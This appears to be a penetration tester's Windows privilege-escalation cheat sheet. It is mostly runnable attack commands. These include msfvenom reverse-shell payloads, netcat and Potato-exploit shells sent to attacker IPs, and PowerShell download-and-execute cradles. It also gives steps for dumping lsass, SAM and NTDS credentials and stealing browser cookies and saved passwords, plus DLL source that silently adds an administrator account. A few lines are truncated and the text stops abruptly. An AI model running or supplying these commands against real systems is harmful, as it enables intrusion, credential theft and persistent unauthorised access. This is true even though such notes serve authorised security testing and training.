# Windows
### Tip 
1. Always check if current user can run command prompt as administrator
### Basic Enum
```
List AppLocker Rules:
Get-AppLockerPolicy -Effective | select -ExpandProperty RuleCollections

Check for installed software:
C:\Program Files

Powershell to search file recursively and silently:
Get-ChildItem -Path "C:\" -Include user.txt -Recurse -File -ErrorAction SilentlyContinue -Force

Display info about local group from command-running computer:
net localgroup "GSOC China"

Display info about local group from DC:
net localgroup "GSOC China" /Domain

Running net localgroup "GSOC China" on DC = Running net localgroup "GSOC China" /domain on domain computer

Display info about domain group:
net group "group name" /domain

Display All Environment Variables:
set

Get Password Policy & Other Account Information:
net accounts

Logged-In Users:
query user
```
### Persmissions
![image](https://github.com/KiritoLoveAsuna/Penetration-Testing/assets/38044499/8093ece9-bbd0-4055-bb7e-f6c8b381b848)
>The permissions on the root of the C: drive are typically more restrictive for security reasons2. Even though the Authenticated Users group has Modify access, this doesn’t override the restrictions placed on the root of the C: drive

(IO) - Inherit Only (applies to subdirectories and files within the directory)  
(OI) - Object Inherit (applies to files)  
(CI) - Container Inherit (applies to subdirectories)  
### check the created owner of folder
```
Get-ACL <FolderPath> | Select-Object Owner
``` 
### LOLBAS
https://lolbas-project.github.io/#  
(similar to gtfobins)
### AutoEnumeration
```
winpeas.exe
wget https://raw.githubusercontent.com/peass-ng/PEASS-ng/refs/heads/master/winPEAS/winPEASps1/winPEAS.ps1 -o winpeas.ps1

PrivescCheck.ps1
powershell -ep bypass -c ". .\PrivescCheck.ps1; Invoke-PrivescCheck"

Snaffler.exe:
Stealthy: Snaffler.exe -s -i C:\
Normal: snaffler.exe -s

SharpUp.exe audit

Seatbelt.exe -group=all -full

powershell.exe -ExecutionPolicy Bypass -File .\jaws-enum.ps1
```
### RunAs
Require GUI access
```
1. runas /user:backupadmin cmd
2. open cmd as admin, input dave2 password
```
Runascs to lateral move
```
runascs.exe username password powershell.exe -r lhost:lport
nc -nlvp 7777
RunasCs.exe svc_mssql trustno1 "C:\xampp\htdocs\uploads\nc.exe 192.168.45.167 4444 -e cmd.exe"
```
Savedcreds
```
cmdkey /list #Displays stored credentials looks for any optential users
#Transfer the reverseshell
runas /savecred /user:admin C:\Temp\reverse.exe
```
### Powershell Script Block Logging
![image](https://github.com/KiritoLoveAsuna/Penetration-Testing/assets/38044499/9c355e20-e841-4c1e-b384-9e53f05aaaa2)

### Find process info
```
tasklist /fi "pid eq <PID>"
Get-Process -Id <PID>
Get-Process ProcessName
Get-Process ProcessName | Select-Object *
tasklist /v /fi "PID eq 664"(shows runner of pid 664)
tasklist /FO TABLE /NH(show all process' pid)
```
### find service with filename
```
wmic service get name,pathname |  findstr /i "backup.exe"
```
### Check permission to start and stop the service
```
"service_name" | Get-ServiceAcl | select -ExpandProperty Access
```
### Check which user runns this service
```
Get-Service -Name "RasMan" | Select-Object Name, Status, DisplayName, UserName
sc qc <service_name>
Get-WmiObject Win32_Process | Where-Object {$_.Name -eq "GPGService.exe"}
Get-WmiObject -Class Win32_Service -Filter "Name='GPGOrchestrator'" | Select-Object StartName,SystemName,StartMode,Name,DisplayName,CreationClassName,PathName,AcceptPause,AcceptStop,Caption,CheckPoint,Description,DesktopInteract,StartType
Get-WmiObject -Class Win32_Service -Filter "Name='GPGOrchestrator'" | Get-Member
(list all objects u can select for Get-WmiObject -Class Win32_Service -Filter "Name='GPGOrchestrator'" command)

```
### Check which exe file using specific dll
```
tasklist /m dllname
tasklist /m (list all process using which dlls)
```

### list relationship between Processes and Services (Windows can't list processes run by privileged users)
```
tasklist /svc
tasklist /svc /fi "imagename eq your_file.exe"
```
### Service Actions
```
Start-Service -Name ""
Stop-Service -Name ""
sc stop servicename
sc start servicename
shutdown /r /t 0
```

### Credential Hunt
```
findstr /SIM /C:"password" *.txt *.ini *.cfg *.config *.xml
findstr /si password *.xml *.ini *.txt *.config
select-string -Path C:\Users\htb-student\Documents\*.txt -Pattern password
gc 'C:\Users\htb-student\AppData\Local\Google\Chrome\User Data\Default\Custom Dictionary.txt' | Select-String password
unattend.xml
(Get-PSReadlineOption).HistorySavePath
foreach($user in ((ls C:\users).fullname)){cat "$user\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadline\ConsoleHost_history.txt" -ErrorAction SilentlyContinue}

. .\SessionGopher.ps1(About
SessionGopher is a PowerShell tool that uses WMI to extract saved session information for remote access tools such as WinSCP, PuTTY, SuperPuTTY, FileZilla, and Microsoft Remote Desktop. It can be run remotely or locally.)
Invoke-SessionGopher -Thorough

.\lazagne.exe all

.\SharpChrome.exe logins|cookies|statekeys /unprotect

rundll32 C:\windows\system32\comsvcs.dll, MiniDump [lsass pid] C:\lsass.dmp full

# ② 这台机器上存了谁的钥匙
procdump64.exe -accepteula -ma lsass.exe C:\temp\lsass.dmp
reg save HKLM\SAM C:\temp\sam.save
reg save HKLM\SYSTEM C:\temp\system.save

# ③ 有没有域管登录过
net session
query user
cmdkey /list
```
###### Windows Autologon
```
HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon
```
###### putty
```
reg query HKEY_CURRENT_USER\SOFTWARE\SimonTatham\PuTTY\Sessions
```
###### WIFI passwords
```
netsh wlan show profile
netsh wlan show profile ssid key=clear
```
###### Decrypt DPAPI Protected PSCredential
```
powershell -command "$cred = Import-Clixml \"C:\Users\nico\Desktop\cred.xml\"; $cred.GetNetworkCredential().Password"
```
Sample cred.xml
```
<Objs Version="1.1.0.1" xmlns="http://schemas.microsoft.com/powershell/2004/04">
  <Obj RefId="0">
    <TN RefId="0">
      <T>System.Management.Automation.PSCredential</T>
      <T>System.Object</T>
    </TN>
    <ToString>System.Management.Automation.PSCredential</ToString>
    <Props>
      <S N="UserName">HTB\Tom</S>
      <SS N="Password">01000000d08c9ddf0115d1118c7a00c04fc297eb01000000e4a07bc7aaeade47925c42c8be5870730000000002000000000003660000c000000010000000d792a6f34a55235c22da98b0c041ce7b0000000004800000a00000001000000065d20f0b4ba5367e53498f0209a3319420000000d4769a161c2794e19fcefff3e9c763bb3a8790deebf51fc51062843b5d52e40214000000ac62dab09371dc4dbfd763fea92b9d5444748692</SS>
    </Props>
  </Obj>
</Objs>
```
```
%SYSTEMDRIVE%\pagefile.sys
%WINDIR%\debug\NetSetup.log
%WINDIR%\repair\sam
%WINDIR%\repair\system
%WINDIR%\repair\software, %WINDIR%\repair\security
%WINDIR%\iis6.log
%WINDIR%\system32\config\AppEvent.Evt
%WINDIR%\system32\config\SecEvent.Evt
%WINDIR%\system32\config\default.sav
%WINDIR%\system32\config\security.sav
%WINDIR%\system32\config\software.sav
%WINDIR%\system32\config\system.sav
%WINDIR%\system32\CCM\logs\\*.log
%USERPROFILE%\ntuser.dat
%USERPROFILE%\LocalS~1\Tempor~1\Content.IE5\index.dat
%WINDIR%\System32\drivers\etc\hosts
C:\ProgramData\Configs\\*
C:\Program Files\Windows PowerShell\\*
```
###### Sticky Notes Database File
```
C:\Users\<user>\AppData\Local\Packages\Microsoft.MicrosoftStickyNotes_8wekyb3d8bbwe\LocalState\plum.sqlite
```

### Firewall
```
netsh advfirewall show currentprofile  
netsh advfirewall show allprofile  
netsh advfirewall firewall show rule name=all
```

### Scheduled Tasks
```
schtasks /query /fo LIST /v
schtasks /query /v /fo list | findstr /i "backup.exe"
schtasks /query /fo LIST /v /tn "backup runner(taskname)" ----for retrieve full task info
Get-ScheduledTask | Where-Object {$_.TaskName -like '*backup*'}
schtasks /query /v /fo CSV | ConvertFrom-Csv | Select 'Author', 'TaskName', 'Task To Run', 'Run As User', 'Next Run Time','Schedule', 'Schedule Type', 'Repeat: Every'

icacls C:\Users\steve\Pictures\BackendCacheCleanup.exe
iwr -Uri http://192.168.119.3/adduser.exe -Outfile BackendCacheCleanup.exe
move .\Pictures\BackendCacheCleanup.exe BackendCacheCleanup.exe.bak
move .\BackendCacheCleanup.exe .\Pictures\
```

### Enumerating Unmounted Disks
```
mountvol
```

### Enumerating Device Drivers and Kernel Modules
```
1. driverquery /v /FO Table  
2. Get-WmiObject Win32_PnPSignedDriver | Select-Object DeviceName, DriverVersion, Manufacturer
```
### N day exploits
```
CVE-2026-109618 / CVE-2026-109619 php2shell, impacts php5.4<php8.5.12
```
### Exploiting Windows Kernel exploits
```
Windows Exploit Suggester - Next Generation
python2 windows-exploit-suggester.py --update
python2 windows-exploit-suggester.py --database 2021-05-13-mssb.xls --systeminfo systeminfo.txt

wmic qfe list brief (check the latest patch date)

MS08-067 affected Windows Server 2000, 2003, and 2008 and Windows XP and Vista
MS17-010
ALPC Task Scheduler 0-Day
CVE-2021-36934 HiveNightmare https://github.com/GossiTheDog/HiveNightmare/tree/master/Release
CVE-2021-1675/CVE-2021-34527 PrintNightmare Import-Module .\cve-2021-1675.ps1 Invoke-Nightmare -DLL "C:\absolute\path\to\your\bindshell.dll"

CVE-2020-0668 https://github.com/RedCursorSecurityConsulting/CVE-2020-0668:
Mozilla Maintenance service runs in the context of SYSTEM and is startable by unprivileged users.The (non-system protected) binary for this service is located below
C:\Program Files (x86)\Mozilla Maintenance Service\maintenanceservice.exe
msfvenom -p windows/x64/shell_reverse_tcp LHOST=10.10.14.3 LPORT=8443 -f exe > maintenanceservice.exe
PS C:\htb> wget http://10.10.15.244:8080/maintenanceservice.exe -O C:\Users\htb-student\Desktop\maintenanceservice.exe
PS C:\htb> wget http://10.10.15.244:8080/maintenanceservice.exe -O C:\Users\htb-student\Desktop\maintenanceservice2.exe
CVE-2020-0668.exe C:\Users\htb-student\Desktop\maintenanceservice.exe "C:\Program Files (x86)\Mozilla Maintenance Service\maintenanceservice.exe"
copy /Y C:\Users\htb-student\Desktop\maintenanceservice2.exe "c:\Program Files (x86)\Mozilla Maintenance Service\maintenanceservice.exe"
nc -nlvp 8443
net start MozillaMaintenance

watson.exe

Set-ExecutionPolicy bypass -Scope process
Import-Module .\Sherlock.ps1
Find-AllVulns
```
### Named Pipes
Listing Named Pipes with Pipelist
```
pipelist.exe /accepteula |  gci \\.\pipe\
```
Reviewing Named Pipe Permissions
```
accesschk /accepteula \\.\Pipe\ -v
```
### Bypass UAC
>User Account Control (UAC) is a feature that enables a consent prompt for elevated activities.
```
1. check C:\Windows\System32\fodhelper.exe
2. REG ADD HKCU\Software\Classes\ms-settings\Shell\Open\command
3. REG ADD HKCU\Software\Classes\ms-settings\Shell\Open\command /v DelegateExecute /t REG_SZ
4. REG ADD HKCU\Software\Classes\ms-settings\Shell\Open\command /d "cmd.exe" /f
5. run fodhelper.exe, whoami /groups
```

```
use exploit/windows/local/bypassuac_eventvwr
set session 1
set target 1(x64,0=x86)
Note to set payload the same arch with session 1's payload，set lhost and lport same with session 1
```
Confirming UAC Status
```
REG QUERY HKEY_LOCAL_MACHINE\Software\Microsoft\Windows\CurrentVersion\Policies\System\ /v EnableLUA
```
Checking UAC Level
```
REG QUERY HKEY_LOCAL_MACHINE\Software\Microsoft\Windows\CurrentVersion\Policies\System\ /v ConsentPromptBehaviorAdmin
```
Exploit
```
https://github.com/hfiref0x/UACME

Import-Module .\Bypass-UAC.ps1
Bypass-UAC -Method UacMethodSysprep|ucmDismMethod|UacMethodMMC2|UacMethodTcmsetup|UacMethodNetOle32
```
### Modifiable Service Executables
```
1. Get-WmiObject win32_service | Select-Object Name, State, PathName | Where-Object {$_.State -like 'Running'} # look for services with path in Program Files
2. icacls "service pathname" # check if current user has permission to replace file with malicious one
3. replace malicious exe with service executable
4. Get-WmiObject -Class Win32_Service -Property StartMode -Filter "Name='Service Name'"
5. sc start service
```
```
.\SharpUp.exe audit
check for === Modifiable Service Binaries ===
```

### Unquoted Service Paths
To list all unquoted service paths (minus built-in Windows services)
```
wmic service get name,pathname |  findstr /i /v "C:\Windows\\" | findstr /i /v """
wmic service get name,displayname,pathname,startmode |findstr /i "Auto" | findstr /i /v "C:\Windows\\" |findstr /i /v """
wmic service get name,displayname,pathname,startmode | findstr /i /v "C:\\Windows\\system32\\" |findstr /i /v """
```

```
Service Path:
C:\Program Files\My Program\My Service\service.exe
The Service will run the executable in path like this:
C:\Program.exe
C:\Program Files\My.exe
C:\Program Files\My Program\My.exe
C:\Program Files\My Program\My service\service.exe

1. check if current user has permission to place malicious bianry into subdirectories of unquoted service path:
   accesschk.exe /accepteula -quv "unquoted path" | icacls "path"

2. check which service runs this executable file
3. restart the service to receive rev shell or msfvenom -p windows/exec CMD="net localgroup administrators username /add" -f exe-service -o service.exe
```

```
Automatic Script:

cp /usr/share/windows-resources/powersploit/Privesc/PowerUp.ps1 .
Import-Module .\PowerUp.ps1
Get-UnquotedService
```

### Writable Services Permission
```
Get-CimInstance -ClassName win32_service | Select Name,State,PathName | Where-Object {$_.State -like 'Running'}
Get-CimInstance -ClassName win32_service | Select Name,State,PathName 
accesschk.exe /accepteula -quvcw ServiceName | (Import-Module .\Get-ServiceAcl.ps1; "ServiceName" | Get-ServiceAcl | select -ExpandProperty Access)| accesschk.exe /accepteula -uwcqv "Authenticated Users" * | accesschk.exe /accepteula -uwcqv "Users" *
If there is Service_Change_Config Permission
sc config WindscribeService binpath="cmd /c net localgroup administrators htb-student /add"
sc stop WindscribeService
sc start WindscribeService
```
```
Automatic Script:
PowerUp.ps1 ->
Get-ModifiableServiceFile

SharpUp.exe audit
check === Modifiable Services ===
```
### Permissive Registry ACLs
```
accesschk.exe /accepteula "mrb3n" -kvuqsw hklm\System\CurrentControlSet\services
sc config ServiceName binpath="cmd /c net localgroup administrators htb-student /add"
```

### Abusing Autorun (Persistence)
```
Get-CimInstance Win32_StartupCommand | select Name, command, Location, User |fl (Startup commands registered in Windows (Registry + Startup folders) through WMI/CIM)
C:\ProgramData\Microsoft\Windows\Start Menu\Programs\StartUp (Files (typically shortcuts) in the All Users Startup folder)
#Check writable permissions and transfer
#The only catch here is the system needs to be restarted or the user need to login again
```
>Note that all the sites where you can find autoruns are already searched by winpeas.exe. However, for a more comprehensive list of auto-executed file you could use autoruns from systinternals:
```
autorunsc.exe -m -nobanner -a * -ct /accepteula
```
### Vulnerable Service 
```
wmic service get Name,DisplayName,State,StartMode
Look for the Nday exploits for each service
```
### Vulnerable Applications
wmic product get Name,Version,Vendor
###### mRemoteNG
```
dir %USERPROFILE%\APPDATA\Roaming\mRemoteNG or where /R C:\ confCons.xml
python3 mremoteng_decrypt.py -s "sPp6b6Tr2iyXIdD/KFNGEWzzUyU84ytR95psoHZAFOcvc8LGklo+XlJ+n+KrpZXUTs2rgkml0V9u8NEBMcQ6UnuOdkerig==" 
```
###### Abuse slack cookie from firefox
```
look for %APPDATA%\Mozilla\Firefox\Profiles\*.default-release\cookies.sqlite
https://raw.githubusercontent.com/juliourena/plaintext/master/Scripts/cookieextractor.py
python3 cookieextractor.py --dbpath "/home/plaintext/cookies.sqlite" --host slack --cookie d
```
###### Abuse Slack cookie from Chromium-based Browsers
```
IEX(New-Object Net.WebClient).DownloadString('https://raw.githubusercontent.com/S3cur3Th1sSh1t/PowerSh
arpPack/master/PowerSharpBinaries/Invoke-SharpChromium.ps1')
Invoke-SharpChromium -Command "cookies slack.com"

if Exception: Could not find file 'C:\Users\lab_admin\AppData\Local\Google\Chrome\User Data\\Default\Cookies'.
copy "$env:LOCALAPPDATA\Google\Chrome\User Data\Default\Network\Cookies" "$env:LOCALAPPDATA\Google\Chrome\User Data\Default\Cookies"
```
###### Clipboard
```
IEX(New-Object Net.WebClient).DownloadString('https://raw.githubusercontent.com/inguardians/Invoke-Clipboard/master/Invoke-Clipboard.ps1')
Invoke-ClipboardLogger
```
### Service DLL Hijacking
>The following is the default search order with SafeDllSearchMode enabled. When it's disabled the current directory escalates to second place. To disable this feature, create the HKEY_LOCAL_MACHINE\System\CurrentControlSet\Control\Session Manager\SafeDllSearchMode registry value and set it to 0 (default is enabled).
```
1.The directory from which the application loaded.
2.The system directory. Use the GetSystemDirectory function to get the path of this directory.(C:\Windows\System32)
3.The 16-bit system directory. There is no function that obtains the path of this directory, but it is searched. (C:\Windows\System)
The Windows directory. Use the GetWindowsDirectory function to get the path of this directory.
(C:\Windows)
4.The current directory.
5.The directories that are listed in the PATH environment variable. Note that this does not include the per-application path
specified by the App Paths registry key. The App Paths key is not used when computing the DLL search path.
```

```
1. Get-CimInstance -ClassName win32_service | Select Name,State,PathName | Where-Object {$_.State -like 'Running'}
2. Use Procmon64.exe(Process Monitor)(require admin privilege)(Bypass: copy the file to local, then use Procmon64.exe)
3. Checked for loaded dlls or missing dlls
4. replace dll with malicious file
5. PS: Restart-Service BetaService
```
![image](https://github.com/KiritoLoveAsuna/Penetration-Testing/assets/38044499/d0995520-1ee4-4c84-88aa-b0b9e1360833)
![image](https://github.com/KiritoLoveAsuna/Penetration-Testing/assets/38044499/b33e1fd2-993c-4c7b-ad5c-7c15b1bb232a)


>Each DLL can have an optional entry point function named DllMain, which is executed when processes or threads attach the DLL  
This function generally contains four cases named DLL_PROCESS_ATTACH, DLL_THREAD_ATTACH, DLL_THREAD_DETACH, DLL_PROCESS_DETACH
```
#include <stdlib.h>
#include <windows.h> //appened code
//name:myDLL.cpp

BOOL APIENTRY DllMain(
HANDLE hModule,// Handle to DLL module
DWORD ul_reason_for_call,// Reason for calling function
LPVOID lpReserved ) // Reserved
{
    switch ( ul_reason_for_call )
    {
        case DLL_PROCESS_ATTACH: // A process is loading the DLL.
        int i;
  	    i = system ("net user dave2 password123! /add"); //appened code
  	    i = system ("net localgroup administrators dave2 /add"); //appened code
        break;
        case DLL_THREAD_ATTACH: // A process is creating a new thread.
        break;
        case DLL_THREAD_DETACH: // A thread exits normally.
        break;
        case DLL_PROCESS_DETACH: // A process unloads the DLL.
        break;
    }
    return TRUE;
}

Cross-compile:
x86_64-w64-mingw32-gcc myDLL.cpp --shared -o myDLL.dll

Replace and restart service:
iwr -uri http://192.168.119.3/myDLL.dll -Outfile myDLL.dll
Restart-Service BetaService
```
### AlwaysInstallElevated
```
reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated

msfvenom -p windows/x64/shell_reverse_tcp LHOST=10.0.2.5 LPORT=443 -a x64 --platform Windows -f msi -o evil.msi
certutil.exe -urlcache -f http://10.0.2.5:8888/evil.msi evil.msi
sudo rlwrap nc- nlvp 443
evil.msi | msiexec /i evil.msi /quiet /qn /norestart
```
### Abusing Server Operators Group
```
Check Writtable Services Under Registry To Current User:

winpeas.exe or accesschk.exe /accepteula -uvwqks  HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Services
```
```
sc qc AppReadiness | PsService.exe security AppReadiness
sc.exe config AppReadiness binPath= "C:\users\svc-printer\documents\rev.exe"
sc start AppReadiness
```
![image](https://github.com/user-attachments/assets/b3dee6e9-4c6f-4324-8af8-3d95e0650cec)
![image](https://github.com/user-attachments/assets/e9a421db-8fce-4d1e-8284-59927a883115)
### Abusing Backup Operators Group
```
import-module .\SeBackupPrivilegeUtils.dll
import-module .\SeBackupPrivilegeCmdLets.dll

If SeBackupPrivilege is disabled, Set-SeBackupPrivilege

Create disk_command.txt:
set context persistent nowriters#
add volume c: alias new1#
create#
expose %new1% z:#

cmd /c diskshadow /s disk_command.txt
Copy-FileSeBackupPrivilege z:\windows\ntds\ntds.dit .\ntds.dit
reg save HKLM\SYSTEM system
reg save HKLM\SAM sam

impacket-secretsdump -sam SAM -system SYSTEM LOCAL
impacket-secretsdump -ntds ntds.dit -system SYSTEM -hashes lmhash:nthash LOCAL
```
Copying a Protected File
```
import-module .\SeBackupPrivilegeUtils.dll
import-module .\SeBackupPrivilegeCmdLets.dll
Copy-FileSeBackupPrivilege 'C:\Confidential\2021 Contract.txt' .\Contract.txt
```
### Abusing Event Log Readers Group
```
wevtutil qe Security /rd:true /f:text | Select-String "/user"
```
```
Get-WinEvent -LogName security | where { $_.ID -eq 4688 -and $_.Properties[8].Value -like '*/user*'} | Select-Object @{name='CommandLine';expression={ $_.Properties[8].Value }}
```
### Abuse DnsAdmins Group
Exploit
```
msfvenom -p windows/x64/exec cmd='net localgroup "Administrators" netadm /add' -f dll -o adduser.dll
sc query dns
sc sdshow dns
transfer adduser.dll to the victim
dnscmd /config /serverlevelplugindll C:\Users\netadm\adduser.dll
sc stop dns
sc start dns
```
Cleanup
```
reg query \\10.129.43.9\HKLM\SYSTEM\CurrentControlSet\Services\DNS\Parameters
reg delete \\10.129.43.9\HKLM\SYSTEM\CurrentControlSet\Services\DNS\Parameters  /v ServerLevelPluginDll
sc start dns
```
### Abuse Print Operators Group
https://github.com/FuzzySecurity/Capcom-Rootkit/blob/master/Driver/Capcom.sys  
https://github.com/tandasat/ExploitCapcom/blob/master/ExploitCapcom/ExploitCapcom/ExploitCapcom.cpp
```
EoPLoadDriver.exe System\CurrentControlSet\Capcom c:\Tools\Capcom.sys

msfvenom -p windows/x64/shell_reverse_tcp LHOST=10.10.14.3 LPORT=4444 -f exe -o reverse.exe
Replace "C:\\Windows\\system32\\cmd.exe" with the path of reverse.exe in ExploitCapcom.cpp
transfer reverse.exe and ExploitCapcom.exe
Execute ExploitCapcom
```
Cleanup
```
reg delete HKCU\System\CurrentControlSet\Capcom
```
### Abuse SeImpersonatePrivilege(GodPotato->JuicyPotatoNG->RoguePotato->PrintSpoofer->JuicyPotato)
>JuicyPotato -> Windows 7/8, Server 2008 R2/2012/2012 R2, early Windows 10/Server 2016
>RoguePotato -> Intended for Windows 10 1809+ and Server 2019 where JuicyPotato stopped working
>PrintSpoofer -> Windows 10 1809+, Server 2019 and similar environments
>JuicyPotatoNG -> Modern Windows (Server 2016/2019/2022, Windows 10/11)
>GodPotato -> Windows Server 2012–2022 and Windows 8–11 (project target)

Named Pipes(PrintSpoofer)->sc query spooler
```
Requirements: SeImpersonatePrivilege has to be enabled
Download address: wget https://github.com/itm4n/PrintSpoofer/releases/download/v1.0/PrintSpoofer64.exe
kali: iwr -uri http://192.168.45.214/PrintSpoofer64.exe -Outfile PrintSpoofer64.exe
victim: .\PrintSpoofer64.exe -i -c powershell.exe(cmd.exe)\

whoami
```
Godpotato
```
GodPotato-NET4.exe
GodPotato.exe -cmd "nc.exe -t -e C:\Windows\System32\cmd.exe 192.168.1.102(LHOST) 2012(LPORT)"
nc.exe -nlvp 2012

Local Shell:
GodPotato.exe -cmd "cmd.exe"

Add User to Privileged Group:
GodPotato.exe -cmd "net user hacker Password123! /add"
GodPotato.exe -cmd "net localgroup Administrators hacker /add"

Affected version:
Windows Server 2012 - Windows Server 2022 Windows8 - Windows 11
```
Check .Net Version
```
Get-ChildItem 'HKLM:\SOFTWARE\Microsoft\NET Framework Setup\NDP' -Recurse
reg query "HKLM\SOFTWARE\Microsoft\Net Framework Setup\NDP" /s
```
![image](https://github.com/user-attachments/assets/cae43a79-e6ba-4c1a-9294-0947fc636b3c)  

Rogue Potato
```
RoguePotato.exe -r 10.10.10.3(LHOST) -e "nc.exe 10.10.10.3 3001 -e cmd.exe" -l 9999
# In some old versions you need to use the "-f" param
RoguePotato.exe -r 10.10.10.10 -c "c:\tools\nc.exe 10.10.10.10 443 -e cmd" -f 9999

nc.exe -nlvp 3001

RoguePotato.exe -r <AttackerIP> -e "shell.exe" -l 9999
```
JuicyPotato  
Visit https://ohpe.it/juicy-potato/CLSID/ for a list of CLSIDs to try.
```
JuicyPotato.exe -l 1337 -c "{9B1F122C-2982-4e91-AA8B-E071D54F2A4D}/{4991d34b-80a1-4291-83b6-3328366b9097}" -p c:\windows\system32\cmd.exe -a "/c C:\wamp\www\nc.exe -e cmd.exe 192.168.45.219 4444" -t *
JuicyPotatoNG.exe -t * -p "shell.exe" -a
```
SharpEfsPotato
```
SharpEfsPotato.exe -p C:\Windows\system32\WindowsPowerShell\v1.0\powershell.exe -a "whoami | Set-Content C:\temp\w.log"
#writes whoami command to w.log file
```
### Token Abuse
Tips: Always try cmd.exe with admin rights to check for more priv  
Full token privileges cheatsheet at https://github.com/gtworek/Priv2Admin  
Always remember to run Import-Module .\Enable-Privilege.ps1 and .\EnableAllTokenPrivs.ps1 with elevated prompt
### SeBackupPrivilege
```
import-module .\SeBackupPrivilegeUtils.dll
import-module .\SeBackupPrivilegeCmdLets.dll

If SeBackupPrivilege is disabled, Set-SeBackupPrivilege

windows: reg save HKLM\SAM C:\users\public\SAM
windows: reg save HKLM\SYSTEM C:\users\public\SYSTEM

copy sam and system to kali

impacket-secretsdump -sam SAM -system SYSTEM LOCAL
impacket-secretsdump -ntds ntds.dit -system SYSTEM -hashes lmhash:nthash LOCAL
```
Copying a Protected File
```
import-module .\SeBackupPrivilegeUtils.dll
import-module .\SeBackupPrivilegeCmdLets.dll
Copy-FileS
```
netexec
```
nxc smb ip -u username -p pwd -M backup_operator
```
### SeRestorePrivilege To System
```
Terminal Version:

.\EnableSeRestorePrivilege.ps1 (Enable SeRestore)
reg query HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\services\seclogon
cmd.exe /c sc qc seclogon
upload nc.exe
.\SeRestoreAbuse.exe "C:\temp\nc.exe 192.168.49.194 4444 -e powershell.exe"
```
### SeManageVolumePrivilege to System
```
C:\xampp\htdocs\uploads>whoami
access\svc_mssql

C:\xampp\htdocs\uploads>SeManageVolumeExploit.exe
Entries changed: 865
DONE

C:\xampp\htdocs\uploads>icacls C:/Windows
C:/Windows NT SERVICE\TrustedInstaller:(F)
           NT SERVICE\TrustedInstaller:(CI)(IO)(F)
           NT AUTHORITY\SYSTEM:(M)
           NT AUTHORITY\SYSTEM:(OI)(CI)(IO)(F)
           BUILTIN\Users:(M)
           BUILTIN\Users:(OI)(CI)(IO)(F)

To set it up we need to:

1. Copy **phoneinfo.dll** to **C:\Windows\System32**
2. Place **Report.wer** file and **WerTrigger.exe** in a same directory.
3. Run WerTrigger.exe.
C:\xampp\htdocs\uploads\enox>WerTrigger.exe
WerTrigger.exe
c:/xampp/htdocs/uploads/nc.exe 192.168.118.23 4444 -e cmd.exe
```
```
https://github.com/xct/SeManageVolumeAbuse?tab=readme-ov-file
./SeManageVolumeAbuse.exe
```
### SeDebug to System
Run: SeDebugAbuse.exe <pid>. This will inject shellcode (you have to copy it into the source) into a process & run it. When targeting a SYSTEM process and you have the SeDebug privilege it will run as SYSTEM even though you normally could not get a handle to a SYSTEM process. Note that some processes are protected (e.g. PID=4) and can not be used as a target. A good alternative is the spool service.
```
https://github.com/xct/SeDebugAbuse
```
Gain NTLM Hash
>If we are unable to load tools on the target for whatever reason
<img width="836" height="323" alt="image" src="https://github.com/user-attachments/assets/a018cab1-cd0f-4586-bbbb-1a44cbfd90fc" />

```
procdump.exe -accepteula -ma lsass.exe lsass.dmp
mimikatz.exe
#log
#sekurlsa::minidump C:\Tools\procdump\lsass.dmp
#sekurlsa::logonpasswords
```
Powershell to get RCE
>grab the PID of a well-known process that runs as SYSTEM (such as LSASS and winlogon - tasklist | findstr "winlogon")
```
Must in elevated command prompt
. .\psgetsys.ps1(. . means dot sourcing the script)
ImpersonateFromParentPid -ppid <parentpid> -command <command to execute> -cmdargs <command arguments>
```
### Abuse SeTakeOwnershipPrivilege
>SeTakeOwnershipPrivilege grants a user the ability to take ownership of any "securable object," meaning Active Directory objects, NTFS files/folders, printers, registry keys, services, and processes.
```
Enable the privilege by Import-Module .\Enable-Privilege.ps1 and .\EnableAllTokenPrivs.ps1 with elevated prompt
takeown /f 'filepath'
icacls 'filepath' /grant current-user:F
```

### PowerUp.ps1
```
Service Enumeration:
Get-ServiceUnquoted                 -   returns services with unquoted paths that also have a space in the name
Get-ModifiableServiceFile           -   returns services where the current user can write to the service binary path or its config
Get-ModifiableService               -   returns services the current user can modify
Get-ServiceDetail                   -   returns detailed information about a specified service
Service Abuse:
Invoke-ServiceAbuse                 -   modifies a vulnerable service to create a local admin or execute a custom command
Write-ServiceBinary                 -   writes out a patched C# service binary that adds a local admin or executes commands
Install-ServiceBinary               -   replaces a service binary with one that adds a local admin or executes commands
Restore-ServiceBinary               -   restores a replaced service binary with the original executable
DLL Hijacking:
Find-ProcessDLLHijack               -   finds potential DLL hijacking opportunities for currently running processes
Find-PathDLLHijack                  -   finds service %PATH% DLL hijacking opportunities
Write-HijackDll                     -   writes out a hijackable DLL
Registry Checks:
Get-RegistryAlwaysInstallElevated   -  checks if the AlwaysInstallElevated registry key is set
Get-RegistryAutoLogon               -   checks for Autologon credentials in the registry
Get-ModifiableRegistryAutoRun       -   checks for any modifiable binaries/scripts (or their configs) in HKLM autoruns
Miscellaneous Checks:
Get-ModifiableScheduledTaskFile     -   find schtasks with modifiable target files
Get-UnattendedInstallFile           -   finds remaining unattended installation files
Get-Webconfig                       -   checks for any encrypted web.config strings
Get-ApplicationHost                 -   checks for encrypted application pool and virtual directory passwords
Get-SiteListPassword                -   retrieves the plaintext passwords for any found McAfee's SiteList.xml files
Get-CachedGPPPassword               -   checks for passwords in cached Group Policy Preferences files
Other Helpers/Meta-Functions:
Get-ModifiablePath                  -   tokenizes an input string and returns the files in it the current user can modify
Get-CurrentUserTokenGroupSid        -   returns all SIDs that the current user is a part of, whether they are disabled or not
Add-ServiceDacl                     -   adds a Dacl field to a service object returned by Get-Service
Set-ServiceBinPath                  -   sets the binary path for a service to a specified value through Win32 API methods
Test-ServiceDaclPermission          -   tests one or more passed services or service names against a given permission set
Write-UserAddMSI                    -   write out a MSI installer that prompts for a user to be added
Invoke-AllChecks                    -   runs all current escalation checks and returns a report

Import-Module .\PowerUp.ps1
Invoke-AllChecks
```
### Windows.old
>Essentially, the Windows.old folder just contains the old Windows system. From the Windows system files to your installed programs and each user account’s settings and files, it’s all here. The new version of Windows just keeps it around in case you’d like to go back to that older version of Windows or in case you need to dig in and find a file.
```
1. Find SAM and SYSTEM file under Windows.old\Windows\System32\
2. download to kali
